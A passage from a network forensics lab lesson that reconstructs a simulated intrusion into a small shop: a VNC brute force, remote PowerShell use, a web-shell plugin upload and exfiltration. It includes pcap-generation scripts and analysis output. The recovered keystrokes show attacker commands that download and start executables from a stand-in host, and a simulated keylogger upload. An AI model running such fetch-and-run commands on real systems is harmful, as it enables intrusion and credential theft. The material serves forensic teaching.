        body = ('id=POS-ADMIN&v=2.1&d=' + base64.b64encode(text.encode()).decode()).encode()
        s = Session(pin, t, (PC[0], PC[1], 50200 + k * 3, 128), (GW_IN, LOG, 80, 51), rtt=0.14)
        s.send(True, (f'POST /v1/up HTTP/1.1\r\nUser-Agent: kbm/2.1\r\nHost: logs.telemetry-sync.example\r\n'
                      f'Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n\r\n').encode() + body)
        s.send(False, b'HTTP/1.1 204 No Content\r\nServer: nginx\r\n\r\n'); s.close()

    # --- day 2, session 2: fetch the "plugin" and use the admin pages in the PC's browser ------------
    import io, zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as z:
        for name, text in [('gallery-lite/gallery-lite.php', '<?php /* Plugin Name: Gallery Lite 1.0.2 */\n' + '// gallery code\n' * 300),
                           ('gallery-lite/cache.php', '<?php /* lab placeholder: the real tool would be here */\n' + '// padding\n' * 120)]:
            z.writestr(zipfile.ZipInfo(name, (2026, 11, 20, 9, 0, 0)), text)
    typed2 = [(T(25, '04:07:22'), '203.0.113.150/u/gallery-lite.zip\n'), (T(25, '04:09:18'), 'shop.hangyeol.example/admin\n'),
              (T(25, '04:09:41'), 'hjyoon\tGyeol!Clay2026\n')]
    operator(T(25, '04:05:02.8'), T(25, '04:14:20'), typed2, cport=50733)
    get(T(25, '04:07:40.2'), '/u/gallery-lite.zip', buf.getvalue(), EDGE, 'application/zip', cport=50377)

    # --- ordinary background: DNS for the shop and some browsing ------------------------------------
    for k, (d, hms, name, ans) in enumerate([(24, '00:31:10.4', 'settings-win.data.microsoft.example', '192.0.2.31'),
                                             (24, '07:20:02.2', 'news.example', '192.0.2.44'),
                                             (25, '00:16:03.3', 'mail.example', '192.0.2.45'),
                                             (25, '09:02:41.9', 'news.example', '192.0.2.44')]):
        t = T(d, hms)
        udp(pin, t, PC[0], GW_IN, PC[1], DNS, 61300 + k, 53, dns_msg(0x6100 + k, name))
        udp(pin, t + 0.03, GW_IN, PC[0], DNS, PC[1], 53, 61300 + k, dns_msg(0x6100 + k, name, answers=[ans], ttl=300), ttl=55)
        get(t + 0.2, '/', b'<html>' + rnd(2400).hex().encode() + b'</html>', EDGE, 'text/html', host=ans, cport=50900 + k)
    pin.close(); pout.close()
    ```

    ```python
    """Derive the gateway's outside view from the LAN-side capture: traffic between the LAN and the
    internet, with the LAN address replaced by the public address (port-preserving NAT).
    Usage: nat512.py inside.pcap outside.pcap"""
    import struct, sys
    def csum(b):
        if len(b) % 2: b += b'\0'
        s = sum(struct.unpack('!%dH' % (len(b) // 2), b))
        while s >> 16: s = (s & 0xffff) + (s >> 16)
        return (~s) & 0xffff
    PUB = bytes([203, 0, 113, 20])
    GW_OUT, ISP = bytes.fromhex('000db94a1002'), bytes.fromhex('00005e000101')
    lan = lambda a: a[0] == 10 and a[1] == 20
    f = open(sys.argv[1], 'rb'); o = open(sys.argv[2], 'wb'); o.write(f.read(24)); n = 0
    while True:
        h = f.read(16)
        if len(h) < 16: break
        s, us, il, ol = struct.unpack('<IIII', h); d = bytearray(f.read(il))
        if d[12:14] != b'\x08\x00': continue
        src, dst = bytes(d[26:30]), bytes(d[30:34])
        if lan(src) == lan(dst): continue                               # LAN-only traffic never reaches the outside
        out = lan(src)
        if out: d[26:30] = PUB
        else: d[30:34] = PUB
        d[0:6], d[6:12] = (ISP, GW_OUT) if out else (GW_OUT, ISP)
        d[22] = d[22] - 1 if out else d[22] + 1                        # one router hop
        ihl = (d[14] & 15) * 4; l4 = 14 + ihl; tot = struct.unpack('!H', d[16:18])[0]
        d[24:26] = b'\0\0'; d[24:26] = struct.pack('!H', csum(bytes(d[14:l4])))
        proto = d[23]; seg = d[l4:14 + tot]
        co = 16 if proto == 6 else 6
        seg[co:co + 2] = b'\0\0'
        ph = bytes(d[26:34]) + struct.pack('!BBH', 0, proto, len(seg))
        c = csum(ph + bytes(seg)) or (0xffff if proto == 17 else 0)
        seg[co:co + 2] = struct.pack('!H', c); d[l4:14 + tot] = seg
        o.write(struct.pack('<IIII', s, us, len(d), len(d)) + d); n += 1
    print(n, 'packets on the outside')
    ```

    `pcapw.py` is the same small pcap writer used in [Lesson 5.9](lab-protocol-reversing.md).

    ```python
    """Minimal pcap writer: Ethernet/IPv4/TCP sessions with handshake, data and FIN."""
    import struct

    def csum(b):
        if len(b) % 2: b += b'\0'
        s = sum(struct.unpack('!%dH' % (len(b)//2), b))
        while s >> 16: s = (s & 0xffff) + (s >> 16)
        return (~s) & 0xffff

    def ip2b(ip): return bytes(int(x) for x in ip.split('.'))

    class Pcap:
        def __init__(self, path):
            self.f = open(path, 'wb')
            self.f.write(struct.pack('<IHHiIII', 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1))
            self.ipid = 0x1200
        def pkt(self, t, smac, dmac, sip, dip, sp, dp, seq, ack, flags, data=b'', ttl=128):
            tcp = struct.pack('!HHIIBBHHH', sp, dp, seq & 0xffffffff, ack & 0xffffffff, 5 << 4, flags, 64240, 0, 0) + data
            ph = ip2b(sip) + ip2b(dip) + struct.pack('!BBH', 0, 6, len(tcp))
            c = csum(ph + tcp)
            tcp = tcp[:16] + struct.pack('!H', c) + tcp[18:]
            self.ipid += 1
            iph = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(tcp), self.ipid & 0xffff, 0x4000, ttl, 6, 0, ip2b(sip), ip2b(dip))
            iph = iph[:10] + struct.pack('!H', csum(iph)) + iph[12:]
            fr = bytes.fromhex(dmac.replace(':', '')) + bytes.fromhex(smac.replace(':', '')) + b'\x08\x00' + iph + tcp
            sec = int(t); us = int(round((t - sec) * 1e6))
            self.f.write(struct.pack('<IIII', sec, us, len(fr), len(fr)) + fr)
        def close(self): self.f.close()

    class Session:
        """TCP session between client c=(mac,ip,port,ttl) and server s=(mac,ip,port,ttl)."""
        def __init__(self, pc, t, c, s, rtt=0.03):
            self.p, self.t, self.c, self.s, self.rtt = pc, t, c, s, rtt
            self.cs, self.ss = 100000 + (hash((c[2], s[2])) % 900000) * 1000, 300000000 + c[2] * 7
            self._raw(c, s, self.cs, 0, 0x02); self.cs += 1; self.t += rtt / 2
            self._raw(s, c, self.ss, self.cs, 0x12); self.ss += 1; self.t += rtt / 2
            self._raw(c, s, self.cs, self.ss, 0x10); self.t += 0.001
        def _raw(self, a, b, seq, ack, fl, data=b''):
            self.p.pkt(self.t, a[0], b[0], a[1], b[1], a[2], b[2], seq, ack, fl, data, ttl=a[3])
        def send(self, from_client, data, gap=0.001, mss=1400):
            a, b = (self.c, self.s) if from_client else (self.s, self.c)
            for i in range(0, len(data), mss):
                chunk = data[i:i + mss]
                if from_client:
                    self._raw(a, b, self.cs, self.ss, 0x18, chunk); self.cs += len(chunk)
                else:
                    self._raw(a, b, self.ss, self.cs, 0x18, chunk); self.ss += len(chunk)
                self.t += gap
            self.t += self.rtt / 2
            if from_client: self._raw(b, a, self.ss, self.cs, 0x10)
            else: self._raw(b, a, self.cs, self.ss, 0x10)
            self.t += 0.001
        def wait(self, sec): self.t += sec
        def close(self):
            self._raw(self.c, self.s, self.cs, self.ss, 0x11); self.cs += 1; self.t += self.rtt / 2
            self._raw(self.s, self.c, self.ss, self.cs, 0x11); self.ss += 1; self.t += self.rtt / 2
            self._raw(self.c, self.s, self.cs, self.ss, 0x10)
            return self.t

    # --- additions for lesson 5.9: UDP, ARP, DNS and TCP keep-alives ---
    def udp(pc, t, smac, dmac, sip, dip, sp, dp, data, ttl=128):
        u = struct.pack('!HHHH', sp, dp, 8 + len(data), 0) + data
        ph = ip2b(sip) + ip2b(dip) + struct.pack('!BBH', 0, 17, len(u))
        u = u[:6] + struct.pack('!H', csum(ph + u) or 0xffff) + u[8:]
        pc.ipid += 1
        iph = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(u), pc.ipid & 0xffff, 0, ttl, 17, 0, ip2b(sip), ip2b(dip))
        iph = iph[:10] + struct.pack('!H', csum(iph)) + iph[12:]
        fr = bytes.fromhex(dmac.replace(':', '')) + bytes.fromhex(smac.replace(':', '')) + b'\x08\x00' + iph + u
        sec = int(t); us = int(round((t - sec) * 1e6))
        pc.f.write(struct.pack('<IIII', sec, us, len(fr), len(fr)) + fr)

    def arp(pc, t, smac, sip, tip, reply_mac=None):
        """ARP request (broadcast) or, with reply_mac set, the reply from tip."""
        if reply_mac is None:
            body = struct.pack('!HHBBH', 1, 0x0800, 6, 4, 1) + bytes.fromhex(smac.replace(':', '')) + ip2b(sip) + b'\0' * 6 + ip2b(tip)
            fr = b'\xff' * 6 + bytes.fromhex(smac.replace(':', '')) + b'\x08\x06' + body
        else:
            body = struct.pack('!HHBBH', 1, 0x0800, 6, 4, 2) + bytes.fromhex(reply_mac.replace(':', '')) + ip2b(tip) + bytes.fromhex(smac.replace(':', '')) + ip2b(sip)
            fr = bytes.fromhex(smac.replace(':', '')) + bytes.fromhex(reply_mac.replace(':', '')) + b'\x08\x06' + body
        fr = fr.ljust(60, b'\0')
        sec = int(t); us = int(round((t - sec) * 1e6))
        pc.f.write(struct.pack('<IIII', sec, us, len(fr), len(fr)) + fr)

    def dns_msg(qid, name, qtype=1, answers=None, ttl=300, flags=None):
        """answers: list of IPv4 strings (A) or None for a query."""
        q = b''.join(bytes([len(p)]) + p.encode() for p in name.split('.')) + b'\0' + struct.pack('!HH', qtype, 1)
        if answers is None:
            return struct.pack('!HHHHHH', qid, 0x0100 if flags is None else flags, 1, 0, 0, 0) + q
        a = b''.join(b'\xc0\x0c' + struct.pack('!HHIH', 1, 1, ttl, 4) + ip2b(ip) for ip in answers)
        return struct.pack('!HHHHHH', qid, 0x8180 if flags is None else flags, 1, len(answers), 0, 0) + q + a

    def keepalive(s, from_client=True):
        """TCP keep-alive: one byte, sequence number one below the next expected; the peer ACKs."""
        if from_client:
            s._raw(s.c, s.s, s.cs - 1, s.ss, 0x10, b'\x00'); s.t += s.rtt / 2
            s._raw(s.s, s.c, s.ss, s.cs, 0x10); s.t += 0.001
    ```

## 2. Step 1 — finding the exfiltration session in NetFlow { #step-netflow }

**Question 1. What filter narrows the card company's details down to that one flow? What are the flow's start time, duration, addresses and ports on both sides, and packets and bytes in each direction?**

**(Lab output)**

```text
$ nfdump -R gw/netflow -N -o "$F" 'host 192.0.2.201 and port 50412'
Date first seen             Duration     Proto      Src IP Addr:Port          Dst IP Addr:Port   Packets    Bytes
2026-11-25 13:41:26.306            2.901 6         203.0.113.20:443   ->      192.0.2.201:50412      359   501286
2026-11-25 13:41:26.306            2.901 6          192.0.2.201:50412 ->     203.0.113.20:443         56     4169
2026-11-25 13:41:26.306            2.901 6           10.20.0.10:443   ->      192.0.2.201:50412      359   501286
2026-11-25 13:41:26.306            2.901 6          192.0.2.201:50412 ->       10.20.0.10:443         56     4169
Summary: total flows: 4, total bytes: 1010910, total packets: 830, avg bps: 2787755, avg pps: 286, avg bpp: 1217
Time window: 2026-11-24 00:31:10 - 2026-11-25 13:44:51
Total flows processed: 2972, passed: 4, Blocks skipped: 0, Bytes read: 225872
Sys: 0.0065s User: 0.0069s Wall: 0.0088s flows/second: 338763.3 Runtime: 0.0088s
```

??? success "Answer"
    `host 192.0.2.201 and port 50412` does the job. Client ports change with every connection, so an IP and port together will almost always narrow it to one. (`-N` prints bytes as they are rather than shortening them to 1.0 M, and `$F` is a preset output format, `fmt:%ts %td %pr %sap -> %dap %pkt %byt`.)

    - Starts at **13:41:26.306** UTC on 25 November 2026 and lasts about **2.9 seconds**
    - Client `192.0.2.201:50412` → server **443/TCP**
    - Server → client **359 packets, 501,286 bytes**; client → server 56 packets, 4,169 bytes

    The same connection shows up as **four lines**. That's because the gateway recorded it on both the **outside (eth0) and inside (eth1)** interfaces. The outside record shows the public address `203.0.113.20`, and the inside record shows the real server behind NAT, `10.20.0.10`. This "duplication" is actually handy, because it links the outside address to the inside one. Just make sure you pick one side when totalling bytes so you **don't count everything twice** (Lesson 3.6).

**Question 2. What does this flow tell you, and which evidence should you look at next?**

??? success "Answer"
    Server port 443, and about 0.5 MB went out from the server in under three seconds. This server takes every request over HTTPS, so the content will be **encrypted**. Rather than diving into packets first, look at the **web server logs**. They'll quickly tell you which URL was requested and how. Save the full packets for later, once you know what you're looking for.

## 3. Step 2 — web server logs { #step-weblogs }

**Question 3. Convert the log times to UTC and find the request that matches the NetFlow record.**

The web server's clock is on Korean time. NetFlow and the pcaps are being read in UTC, so convert the logs to UTC as well. Leave the originals alone and work on a **copy**.

??? example "utc512.py — converting Apache log times to UTC"
    ```python
    """Rewrite Apache log timestamps ([25/Nov/2026:22:41:26 +0900]) in UTC. Usage: utc512.py LOG > LOG.utc"""
    import datetime, re, sys
    def fix(m):
        t = datetime.datetime.strptime(m.group(1), '%d/%b/%Y:%H:%M:%S %z').astimezone(datetime.timezone.utc)
        return '[' + t.strftime('%d/%b/%Y:%H:%M:%S +0000') + ']'
    for line in open(sys.argv[1]):
        sys.stdout.write(re.sub(r'\[([^\]]+ [+-]\d{4})\]', fix, line, count=1))
    ```

**(Lab output)**

```text
$ python3 $S/utc512.py web/logs/ssl_request_log > $W/utc-ssl_request_log
$ python3 $S/utc512.py web/logs/ssl_access_log > $W/utc-ssl_access_log
$ grep 192.0.2.201 $W/utc-ssl_request_log | sort -k8 -nr | head -3
[25/Nov/2026:13:44:51 +0000] 192.0.2.201 TLSv1.2 AES128-SHA "POST /content/plugins/gallery-lite/cache.php HTTP/1.1" 1156
[25/Nov/2026:13:41:26 +0000] 192.0.2.201 TLSv1.2 AES128-SHA "POST /content/plugins/gallery-lite/cache.php HTTP/1.1" 477140
[25/Nov/2026:13:25:10 +0000] 192.0.2.201 TLSv1.2 AES128-SHA "POST /content/plugins/gallery-lite/cache.php HTTP/1.1" 1114
```

??? success "Answer"
    You already know the flow's size (about 0.5 MB), so sorting by **response size** (the last field) brings it straight to the top.

    - **13:41:26 UTC on 25 November 2026**, `192.0.2.201`, **TLSv1.2, AES128-SHA**
    - `POST /content/plugins/gallery-lite/cache.php`, response **477,140 bytes**

    The response size (body only) is smaller than NetFlow's 501,286 bytes because HTTP headers, TLS records and TCP/IP headers get added on top. The log alone can't tell you **what was sent** in the POST. Apache's default log doesn't record POST bodies.

    Note the cipher suite `AES128-SHA` too. With no `ECDHE` in front, it uses **RSA key exchange**. That becomes important in section 7.

**Question 4. Group the requests to that URI by client IP and method. What are the first and last times, and how many are there?**

**(Lab output)**

```text
$ grep 'cache.php' $W/utc-ssl_access_log | awk '{k=$1" "substr($6,2); if(!(k in f)) f[k]=$4; l[k]=$4; n[k]++} END {for(k in n) print k, substr(f[k],2), substr(l[k],2), n[k]}' | sort -k3
10.20.0.42 GET 25/Nov/2026:04:12:30 25/Nov/2026:04:12:30 1
192.0.2.201 GET 25/Nov/2026:13:12:04 25/Nov/2026:13:12:31 2
192.0.2.201 POST 25/Nov/2026:13:14:02 25/Nov/2026:13:44:51 9
```

??? success "Answer"
    | Client | Method | First (UTC) | Last (UTC) | Count |
    | --- | --- | --- | --- | --- |
    | `10.20.0.42` | GET | 11-25 04:12:30 | 11-25 04:12:30 | 1 |
    | `192.0.2.201` | GET | 11-25 13:12:04 | 11-25 13:12:31 | 2 |
    | `192.0.2.201` | POST | 11-25 13:14:02 | 11-25 13:44:51 | 9 |

    What stands out is that **the office admin PC (`10.20.0.42`)** opened this file nine hours before anyone outside did. As if it were **checking the install had worked**.

According to Hyejin, the standard release of this shop software **doesn't include** a plugin called `gallery-lite`. The `cache.php` left on the server looked a lot like a publicly available web shell (in the lab its contents have been replaced with a placeholder). So how did the plugin get there?

**Question 5. Apart from the `cache.php` requests, find any requests related to this plugin or to the admin pages.**

**(Lab output)**

```text
$ grep -v 'cache.php' $W/utc-ssl_access_log | grep -E 'gallery|/admin'
10.20.0.42 - - [24/Nov/2026:07:31:12 +0000] "GET /admin/login HTTP/1.1" 200 148
10.20.0.42 - - [24/Nov/2026:07:31:40 +0000] "POST /admin/login HTTP/1.1" 302 -
10.20.0.42 - - [24/Nov/2026:07:31:40 +0000] "GET /admin/ HTTP/1.1" 200 18092
10.20.0.42 - - [25/Nov/2026:04:09:31 +0000] "GET /admin/login HTTP/1.1" 200 148
10.20.0.42 - - [25/Nov/2026:04:09:58 +0000] "POST /admin/login HTTP/1.1" 302 -
10.20.0.42 - - [25/Nov/2026:04:09:58 +0000] "GET /admin/ HTTP/1.1" 200 18092
10.20.0.42 - - [25/Nov/2026:04:10:44 +0000] "GET /admin/plugins HTTP/1.1" 200 18092
10.20.0.42 - - [25/Nov/2026:04:11:52 +0000] "POST /admin/plugins/upload HTTP/1.1" 302 -
10.20.0.42 - - [25/Nov/2026:04:11:52 +0000] "GET /admin/plugins?activated=gallery-lite HTTP/1.1" 200 18092
```

??? success "Answer"
    - **11-24 07:31** UTC (16:31 Korean time): an admin login from the admin PC. Hyejin says she was updating product details that afternoon. Looks **legitimate**.
    - **11-25 04:09–04:11** UTC (13:09–13:11 Korean time): another login from the same PC → plugin list → **`POST /admin/plugins/upload`** → `?activated=gallery-lite`. That's the plugin being uploaded and switched on.

    Hyejin is horrified. At lunchtime on the 25th she was out meeting a kiln repairer, and she never uploaded a plugin. On top of that, `/admin` only opens **from inside the office**. So how did an outside attacker use the admin pages **from the office PC**?

    Then Hyejin remembers something. While setting up the shop, she wanted to use the admin PC from home too, so she briefly set the gateway to **forward the VNC port (5900/TCP) to the admin PC**. And she forgot to remove it.

## 4. Step 3 — finding VNC in NetFlow { #step-vnc-flows }

**Question 6. Which outside addresses talked to the admin PC on port 5900? How many flows per address?**

**(Lab output)**

```text
$ nfdump -R gw/netflow/eth1 -q -o 'fmt:%sa %da' 'host 10.20.0.42 and port 5900' | sort | uniq -c
      5       10.20.0.42       192.0.2.77
    642       10.20.0.42    198.51.100.66
      5       192.0.2.77       10.20.0.42
    642    198.51.100.66       10.20.0.42
```

**Question 7. For each address, summarise the active period and what the flows look like.**

**(Lab output)**

```text
$ nfdump -R gw/netflow/eth1 -q -N -O tstart -o 'fmt:%ts %td' 'src host 198.51.100.66 and dst port 5900' | awk 'NR==1{f=$1" "$2} {n++; d+=$3; l=$1" "$2} END {printf "flows %d  first %s  last %s  avg %.1f s\n", n, f, l, d/n}'
flows 642  first 2026-11-24 02:17:30.374  last 2026-11-24 05:15:12.250  avg 0.6 s
$ nfdump -R gw/netflow/eth1 -O tstart -o "$F" 'host 192.0.2.77'
Date first seen             Duration     Proto      Src IP Addr:Port          Dst IP Addr:Port   Packets    Bytes
2026-11-24 06:02:10.400     00:05:05.610 TCP         192.0.2.77:49822 ->       10.20.0.42:5900       332    14966
2026-11-24 06:02:10.445     00:05:03.420 TCP         10.20.0.42:5900  ->       192.0.2.77:49822      725   692843
2026-11-24 06:07:16.056     00:05:04.320 TCP         10.20.0.42:5900  ->       192.0.2.77:49822      964   603696
2026-11-24 06:07:16.103     00:05:06.560 TCP         192.0.2.77:49822 ->       10.20.0.42:5900       630    29430
2026-11-24 06:12:22.709     00:04:09.922 TCP         10.20.0.42:5900  ->       192.0.2.77:49822      599   564472
2026-11-24 06:12:22.756     00:04:09.920 TCP         192.0.2.77:49822 ->       10.20.0.42:5900       275    12398
2026-11-25 04:05:02.800     00:05:03.554 TCP         192.0.2.77:50733 ->       10.20.0.42:5900       489    22542
2026-11-25 04:05:02.845     00:05:01.523 TCP         10.20.0.42:5900  ->       192.0.2.77:50733      832   623219
2026-11-25 04:10:06.400     00:04:15.956 TCP         10.20.0.42:5900  ->       192.0.2.77:50733      601   564616
2026-11-25 04:10:06.447     00:04:15.954 TCP         192.0.2.77:50733 ->       10.20.0.42:5900       282    12712
Summary: total flows: 10, total bytes: 3.1 M, total packets: 5729, avg bps: 314, avg pps: 0, avg bpp: 548
Time window: 2026-11-24 00:31:10 - 2026-11-25 13:44:51
Total flows processed: 1398, passed: 10, Blocks skipped: 0, Bytes read: 106248
Sys: 0.0088s User: 0.0000s Wall: 0.0042s flows/second: 335160.7 Runtime: 0.0042s
```

??? success "Answer"
    | Address | First | Last | Flows (one direction) | What it looks like |
    | --- | --- | --- | --- | --- |
    | `198.51.100.66` | 11-24 02:17:30 | 11-24 05:15:12 | 642 | **Over 600 short connections across three hours**, averaging 0.6 seconds |
    | `192.0.2.77` | 11-24 06:02:10 | 11-24 06:16:32 | 3 (1 connection) | One connection lasting **about 14 minutes**, about 1.9 MB from the PC outwards |
    | `192.0.2.77` | 11-25 04:05:02 | 11-25 04:14:22 | 2 (1 connection) | One connection lasting **about 9 minutes**, about 1.2 MB from the PC outwards |

    - The pattern from `198.51.100.66` is **password brute-forcing**. Connect, drop straight away, reconnect, over and over, about every 15 seconds.
    - The `192.0.2.77` connections are long, with **far more going from the PC outwards**. That's what **real remote control** looks like, with the screen being sent to the remote user.
    - The 14-minute connection is split into three flows because nfpcapd cuts long flows and exports them **every 5 minutes (300 seconds)** (the active timeout from Lesson 3.2). Flows whose start times run on from each other should be read together as **the same connection**.
    - The second session (11-25 04:05–04:14) **neatly wraps around** the admin login and plugin upload in the web logs (04:09–04:11).

What did `198.51.100.66` do before the brute force? Look at the outside (eth0) records.

**Question 8. What did `198.51.100.66` do before the brute force? Which ports answered? How does it differ from the inside (eth1) records?**

**(Lab output)**

```text
$ nfdump -R gw/netflow/eth0 -q -O tstart -o 'fmt:%ts %dp' 'src host 198.51.100.66 and dst host 203.0.113.20 and flags S and not flags A' | awk 'NR==1{f=$1" "$2} {p[$3]=1; n++; l=$1" "$2} END {printf "%d SYN flows to %d ports, %s - %s\n", n, length(p), f, l}'
196 SYN flows to 196 ports, 2026-11-24 02:10:04.100 - 2026-11-24 02:21:37.439
$ nfdump -R gw/netflow/eth0 -q -o 'fmt:%sp' 'src host 203.0.113.20 and dst host 198.51.100.66 and flags SA' -t 2026/11/24.02:00:00-2026/11/24.02:30:00 | sort -n | uniq -c
      1     80
      1    443
      1   5900
$ nfdump -R gw/netflow/eth1 -q -o 'fmt:%ts %sap -> %dap %flg' 'src host 198.51.100.66' -t 2026/11/24.02:00:00-2026/11/24.02:30:00
2026-11-24 02:10:26.470    198.51.100.66:54425 ->       10.20.0.10:80    ...A.RS.
2026-11-24 02:11:13.681    198.51.100.66:43169 ->       10.20.0.10:443   ...A.RS.
2026-11-24 02:17:30.374    198.51.100.66:49619 ->       10.20.0.42:5900  ...A.RS.
```

??? success "Answer"
    - For about 11 minutes, 02:10–02:21 UTC, it sent SYNs to **196 ports** on the public address. That's a **port scan**.
    - Only **80, 443 and 5900** answered (SYN+ACK). Only the ports the gateway forwards were open. The gateway quietly dropped the rest.
    - **Only these three ports appear in the inside records**, because dropped probes never get inside. The same event leaves different evidence depending on **where you're looking from**. The inside flows carry the flags `A.RS` (SYN, ACK, RST), which means the scanner completed the connection and then tore it down straight away.
    - One of the 642 flows from earlier (02:17:30) is this scan's probe of port 5900. The brute force starts at 02:35.

    Put together: **the 02:10 scan found 5900 open → password guessing from 02:35**. That explains how a shop that isn't even in search engines got targeted. The attacker didn't find the shop. They **swept internet address ranges and found an open VNC port**.

## 5. Step 4 — looking at the VNC sessions in the pcaps { #step-vnc-pcap }

Now that you know what to look at, drop down to the full packets. Cut out just port 5900 and merge it into one file. Use a **loop** so the same command works even with hundreds of files.

**Question 9. How many VNC authentication results are there, and what values?**

**(Lab output)**

```text
$ for f in gw/pcaps/eth1_*; do tcpdump -n -r $f -w $W/vnc.$(basename $f) "tcp and port 5900" 2>/dev/null; done
$ mergecap -F pcap -w $W/vnc.pcap $W/vnc.eth1_*
$ tshark -n -r $W/vnc.pcap -Y 'vnc.auth_result' -T fields -e ip.dst -e vnc.auth_result -e vnc.auth_error | sort | uniq -c
      2 192.0.2.77	False	
      1 198.51.100.66	False	
    640 198.51.100.66	True	Authentication failed
```

??? success "Answer"
    In tshark 4.2, `vnc.auth_result` comes out as **True/False**. Despite the name, **True means failure** (value 1) and False means success (value 0). If that's confusing, check `vnc.auth_error` (the failure reason string) alongside it.

    | Remote | Result | Count |
    | --- | --- | --- |
    | `198.51.100.66` | failed (`Authentication failed`) | **640** |
    | `198.51.100.66` | succeeded | **1** |
    | `192.0.2.77` | succeeded | 2 |

    Hundreds of failures from one address followed by **a single success** is almost certainly a **successful brute force**. Shortly afterwards, **a different address** (`192.0.2.77`) logs in on the first try. One tool finds the password and someone else actually comes in. It's a common division of labour.

**Question 10. When did authentication succeed, and for whom?**

**(Lab output)**

```text
$ tshark -n -r $W/vnc.pcap -Y 'vnc.auth_result == 0' -T fields -e frame.number -e frame.time -e ip.dst -e tcp.dstport
12820	Nov 24, 2026 05:15:12.703112000 UTC	198.51.100.66	51878
12840	Nov 24, 2026 06:02:10.773000000 UTC	192.0.2.77	49822
16365	Nov 25, 2026 04:05:03.173000000 UTC	192.0.2.77	50733
$ tshark -n -r $W/vnc.pcap -Y 'vnc.desktop_name' -T fields -e frame.time -e ip.dst -e vnc.desktop_name
Nov 24, 2026 06:02:10.867000000 UTC	192.0.2.77	POS-ADMIN
Nov 25, 2026 04:05:03.266999000 UTC	192.0.2.77	POS-ADMIN
```

The brute force succeeded at **05:15:12**, and 47 minutes later `192.0.2.77` came in. The desktop name the server reported is `POS-ADMIN`.

**Question 11. What did the remote user type?**

VNC sends the screen, but **keystrokes go as KeyEvent messages**. This session isn't encrypted (VNC's standard authentication only checks the password and doesn't encrypt the content), so the keystrokes can be recovered as they were.

??? example "vnckeys512.py — recovering input from KeyEvents"
    ```python
    """Rebuild what was typed over VNC from KeyEvent messages (key-down only).
    Each line is stamped with the time of its first key.
    Input: tshark -T fields -e tcp.stream -e frame.time_epoch -e vnc.key_down -e vnc.key  (on stdin)"""
    import sys, datetime
    NAMES = {0xff0d: '[ENTER]', 0xff09: '[TAB]', 0xff08: '[BKSP]', 0xff1b: '[ESC]'}
    cur, line, start = None, '', None
    def flush():
        global line, start
        if line: print(f'  {start} UTC  {line}')
        line, start = '', None
    for row in sys.stdin:
        stream, ts, downs, keys = (row.rstrip('\n').split('\t') + ['', '', ''])[:4]
        for down, key in zip(downs.split(','), keys.split(',')):
            if down not in ('True', '1'): continue
            if stream != cur:
                flush(); print(f'tcp.stream {stream}'); cur = stream
            k = int(key, 16)
            if start is None:
                start = datetime.datetime.fromtimestamp(float(ts), datetime.timezone.utc).strftime('%Y-%m-%d %H:%M:%S')
            line += NAMES.get(k, chr(k) if 32 <= k < 127 else f'[0x{k:x}]')
            if k == 0xff0d: flush()
    flush()
    ```

**(Lab output)**

```text
$ tshark -n -r $W/vnc.pcap -Y 'vnc.key' -T fields -e tcp.stream -e frame.time_epoch -e vnc.key_down -e vnc.key | python3 $S/vnckeys512.py
tcp.stream 642
  2026-11-24 06:08:31 UTC  powershell[ENTER]
  2026-11-24 06:09:20 UTC  iwr http://203.0.113.150/u/kbm.exe -OutFile $env:APPDATA\kbm.exe[ENTER]
  2026-11-24 06:10:03 UTC  iwr http://203.0.113.150/u/kbm.dat -OutFile $env:APPDATA\kbm.dat[ENTER]
  2026-11-24 06:10:48 UTC  start $env:APPDATA\kbm.exe[ENTER]
  2026-11-24 06:11:20 UTC  exit[ENTER]
tcp.stream 643
  2026-11-25 04:07:23 UTC  203.0.113.150/u/gallery-lite.zip[ENTER]
  2026-11-25 04:09:18 UTC  shop.hangyeol.example/admin[ENTER]
  2026-11-25 04:09:41 UTC  hjyoon[TAB]Gyeol!Clay2026[ENTER]
```

??? success "Answer"
    - **11-24 06:08**, first session: opened PowerShell, downloaded `kbm.exe` and `kbm.dat` from `203.0.113.150`, and ran `kbm.exe`.
    - **11-25 04:07**, second session: downloaded `gallery-lite.zip` in the browser, then logged in to the admin pages with **Hyejin's username and password**.

    **How did the attacker know the admin password?** The next step answers that.

## 6. Step 5 — what the PC did during the remote session { #step-downloads }

**Question 12. During the first remote session, what did the admin PC talk to besides VNC and DNS? Did anything carry on afterwards?**

**(Lab output)**

```text
$ nfdump -R gw/netflow/eth1 -O tstart -o "$F" 'host 10.20.0.42 and not port 5900 and not port 53 and not host 10.20.0.10' -t 2026/11/24.06:02:00-2026/11/24.06:17:00
Date first seen             Duration     Proto      Src IP Addr:Port          Dst IP Addr:Port   Packets    Bytes
2026-11-24 06:09:36.400     00:00:00.518 TCP         10.20.0.42:50061 ->    203.0.113.150:80           6      407
2026-11-24 06:09:36.480     00:00:00.358 TCP      203.0.113.150:80    ->       10.20.0.42:50061       38    50303
2026-11-24 06:10:17.900     00:00:00.484 TCP         10.20.0.42:50063 ->    203.0.113.150:80           6      407
2026-11-24 06:10:17.980     00:00:00.324 TCP      203.0.113.150:80    ->       10.20.0.42:50063        4     1328
Summary: total flows: 4, total bytes: 52445, total packets: 54, avg bps: 9993, avg pps: 1, avg bpp: 971
Time window: 2026-11-24 06:02:00 - 2026-11-24 06:17:00
Total flows processed: 1398, passed: 4, Blocks skipped: 0, Bytes read: 106248
Sys: 0.0000s User: 0.0079s Wall: 0.0041s flows/second: 340493.4 Runtime: 0.0041s
$ nfdump -R gw/netflow/eth1 -q -O tstart -o 'fmt:%ts %dap %byt' 'src host 10.20.0.42 and dst host 198.51.100.88'
2026-11-24 06:41:05.200    198.51.100.88:80         462
2026-11-24 07:12:44.800    198.51.100.88:80         499
2026-11-24 07:43:19.500    198.51.100.88:80         563
2026-11-24 08:14:02.900    198.51.100.88:80         499
2026-11-24 09:20:37.100    198.51.100.88:80         466
2026-11-25 00:15:51.000    198.51.100.88:80         458
2026-11-25 04:42:10.600    198.51.100.88:80         619
2026-11-25 05:30:08.300    198.51.100.88:80         454
```

??? success "Answer"
    - At 06:09:36 and 06:10:17 it received about 50 KB and 1.3 KB from `203.0.113.150:80`. The times match the two `iwr` lines in the keystrokes. It's **plain HTTP**, so you can read the content straight away.
